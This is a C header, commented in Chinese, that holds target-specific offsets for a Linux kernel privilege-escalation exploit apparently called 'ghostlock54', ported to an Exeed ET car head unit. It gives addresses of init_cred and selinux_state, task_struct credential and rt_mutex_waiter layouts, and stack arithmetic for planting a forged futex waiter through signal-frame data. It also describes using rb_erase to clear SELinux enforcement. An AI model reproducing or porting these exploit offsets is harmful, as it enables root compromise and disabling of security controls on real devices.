/* kernel_offsets.h -- Exeed ET / SA8155P / 5.4.86-qgki-ga13dd3ad5c85-dirty
 *
 * 移植自 qunbot/ghostlock54-OPPO-Reno7-5G（5.4.254 基线）。
 * 所有符号偏移 = vmlinux.elf 符号地址 − _text(0xffffffc010080000)，
 * 由 llvm-nm 直接读出；结构体/栈几何由 llvm-objdump 反汇编确认。
 */
#ifndef GHOSTLOCK54_KERNEL_OFFSETS_H
#define GHOSTLOCK54_KERNEL_OFFSETS_H

#include <stdint.h>

#define LINK_TEXT UINT64_C(0xffffffc010080000)

/* ---- 符号偏移（llvm-nm -n vmlinux.elf） ------------------------------ */
#define OFF_INIT_TASK             UINT64_C(0x020FC300) /* init_task            */
#define OFF_INIT_CRED             UINT64_C(0x02107C18) /* init_cred            */
#define OFF_SELINUX_STATE         UINT64_C(0x022DD698) /* selinux_state        */
#define OFF_LOG_BUF               UINT64_C(0x0226416C) /* __log_buf            */
#define OFF_TASK_STATE            UINT64_C(0x04894F4)  /* task_state()         */
#define OFF_FUTEX_WAIT_REQUEUE_PI UINT64_C(0x027FD1C)  /* futex_wait_requeue_pi*/
#define OFF_KALLSYMS_LOOKUP_NAME  UINT64_C(0x028EEF4)  /* kallsyms_lookup_name */
#define OFF_SEL_READ_ENFORCE      UINT64_C(0x062A44C)  /* sel_read_enforce()   */

/* selinux_state 是 __randomize_layout 结构体，字段偏移逐 build 随机。
 * 本 build 由 sel_write_enforce / sel_read_enforce / avc_denied 反汇编确认：
 *   ldrb w22,[x21,#0x1]   ; old enforcing
 *   strb w8, [x21,#0x1]   ; set enforcing
 *   ldrb w12,[x0, #0x1]   ; avc_denied(state)->enforcing
 * 即 enforcing 位于 selinux_state + 1（checkreqprot 在 +2，avc 指针在 +0x10）。
 */
#define SELINUX_ENFORCING_OFF     UINT64_C(0x1)

/* ---- task_struct 字段偏移（remove_waiter / rt_mutex_adjust_pi 反汇编） */
#define TASK_PI_LOCK              UINT64_C(0x80C)
#define TASK_PI_WAITERS           UINT64_C(0x818)
#define TASK_PI_WAITERS_LEFTMOST  UINT64_C(0x820)
#define TASK_PI_BLOCKED_ON        UINT64_C(0x830)
#define TASK_CRED                 UINT64_C(0x740)
#define TASK_REAL_CRED            UINT64_C(0x738)
#define TASK_SECCOMP              UINT64_C(0x7E8)

/* ---- rt_mutex_waiter 布局（5.4） ------------------------------------- */
#define WAITER_TREE_ENTRY         UINT64_C(0x00) /* rb_node 80 bytes total  */
#define WAITER_PI_TREE_ENTRY      UINT64_C(0x18)
#define WAITER_TASK               UINT64_C(0x30)
#define WAITER_LOCK               UINT64_C(0x38)
#define WAITER_PRIO               UINT64_C(0x40)
#define WAITER_DEADLINE           UINT64_C(0x48)
#define WAITER_SIZE               UINT64_C(0x50)

/* ---- 栈几何（本内核实测反汇编） --------------------------------------
 *
 * 设 H = 系统调用处理器入口 sp：
 *   pt_regs 基址        = stack + 0x3ec0
 *   el0_svc_handler      stp x29,x30,[sp,#-0x10]!
 *   el0_svc_common       stp x29,x30,[sp,#-0x40]!
 *   => H = stack + 0x3e70，即 H & 0x3fff = 0x3e70
 *
 *   __arm64_sys_futex          sub sp,#0x70
 *   do_futex                   sub sp,#0x20
 *   futex_wait_requeue_pi      sub sp,#0x1a0, waiter @ sp+0x98
 *   => waiter = H - 0x230 + 0x98 = H - 0x198
 *
 *   __arm64_sys_rt_sigreturn   sub sp,#0x30
 *   restore_sigframe           sub sp,#0x60
 *   restore_fpsimd_context     sub sp,#0x30 / sub sp,#0x220
 *   => fpsimd 局部缓冲 = H - 0x2E0，copy_from_user 0x200 字节写入 vregs
 *
 * 因此把信号帧 vregs 偏移 X 的数据落到 waiter 上需要：
 *   (H - 0x2E0) + X = H - 0x198  =>  X = 0x148
 *
 * 参考实现 5.4.254 的 waiter 在其 futex 帧 +0x58（= H-0x1D8），故其
 * X = 0x108；ET 的 waiter 在 +0x98，必须用 0x148。两者差 0x40。
 */
#define STACK_H_LOW14             UINT64_C(0x3E70) /* H & 0x3fff 校验值       */
#define WAITER_FROM_H             UINT64_C(0x198)
#define FPSIMD_BASE_FROM_H        UINT64_C(0x2E0)
#define STAMP_VREGS_OFF           UINT64_C(0x148) /* = 0x2E0 - 0x198         */
#define FAKE_LOCK_FROM_H          UINT64_C(0x2D8) /* H-0x2D8 = vregs+0x08    */
#define FAKE_LOCK_VREGS_OFF       UINT64_C(0x08)
#define FAKE_LOCK_SPAN            UINT64_C(0x58)  /* rt_mutex 结构覆盖范围    */

/* KASLR：映像基址 2MiB 对齐，_text = image_base + 0x80000 */
#define TEXT_LOW21                UINT64_C(0x80000)
#define SELINUX_STATE_LOW21       UINT64_C(0x15D698)
#define SEL_READ_ENFORCE_SAMPLE_LOW21 UINT64_C(0xAA4A4) /* fun+0x58 ldrb 处    */

/* __log_buf 为 0x40000 字节（log_next_idx - __log_buf），
 * (log_start + 0xffff) & ~0xffff 落在 buffer 内且低 16 位为 0，
 * 作为 rb_erase 的 value：既可直接清零 enforcing(+1)，又可安全解引用。 */
#define LOG_BUF_SIZE              UINT64_C(0x40000)

#endif /* GHOSTLOCK54_KERNEL_OFFSETS_H */
